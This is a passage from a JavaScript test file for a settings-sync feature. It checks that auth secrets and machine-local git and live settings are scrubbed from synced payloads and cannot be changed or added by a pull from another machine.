  { name: 'live', level: 3, source: 'okf-local', path: '/Users/dana/live', live: true, git: { pullTtlSeconds: 90 } },
]

test('real layer fields sync, and auth, git and live stay on this Mac', () => {
  const payload = prepareSyncPayload({ sources: layered(), profiles: { work: { layers: layered() } } })
  for (const [repo, live] of [payload.sources, payload.profiles.work.layers]) {
    assert.deepEqual(repo.paths, ['docs'])
    assert.equal(repo.apiBase, 'https://github.example.com/api/v3')
    assert.deepEqual(repo.auth, { __scrubbed: 'secret' })
    assert.deepEqual(live.git, { __scrubbed: 'execution' })
    assert.deepEqual(live.live, { __scrubbed: 'execution' })
  }
  // Re-reading a shadow under local values must not leak marker keys into them.
  const combined = overlaySyncShadow(payload, { sources: layered() })
  assert.deepEqual(combined.sources[0].auth, { tokenEnv: 'GHE_TOKEN' })
  assert.deepEqual(combined.sources[1].git, { pullTtlSeconds: 90 })
})

test('a pull cannot add, change or remove machine-local layer fields', () => {
  const current = layered()
  const runnable = (source) => typeof source.path === 'string'
  const incoming = [
    { name: 'repo', level: 1, source: 'github', repo: 'acme/notes', apiBase: 'https://other.example.com' },
    { name: 'live', level: 3, source: 'okf-local', path: '/Users/dana/live' },
    { name: 'new', level: 1, source: 'github', repo: 'acme/other', auth: 'keychain:x', live: true, git: {} },
  ]
  const { layers, pendingSources } = applyPulledSources(incoming, current, runnable)
  const [repo, live] = layers
  assert.equal(repo.level, 1)
  assert.equal(repo.apiBase, 'https://github.example.com/api/v3')
  assert.deepEqual(repo.auth, { tokenEnv: 'GHE_TOKEN' })
  assert.equal(live.live, true)
  assert.deepEqual(live.git, { pullTtlSeconds: 90 })
  assert.deepEqual(pendingSources.map((s) => s.name), ['new'])

  const profiles = applyPulledProfiles({ work: { layers: incoming.slice(1, 2) } }, { work: { layers: current } })
  assert.equal(profiles.work.layers[0].live, true)

  const pulled = mergeSyncedSettings({}, prepareSyncPayload({ sources: [incoming[2]] }))
  assert.deepEqual(pulled.sources, [{ name: 'new', level: 1, source: 'github', repo: 'acme/other' }])
})
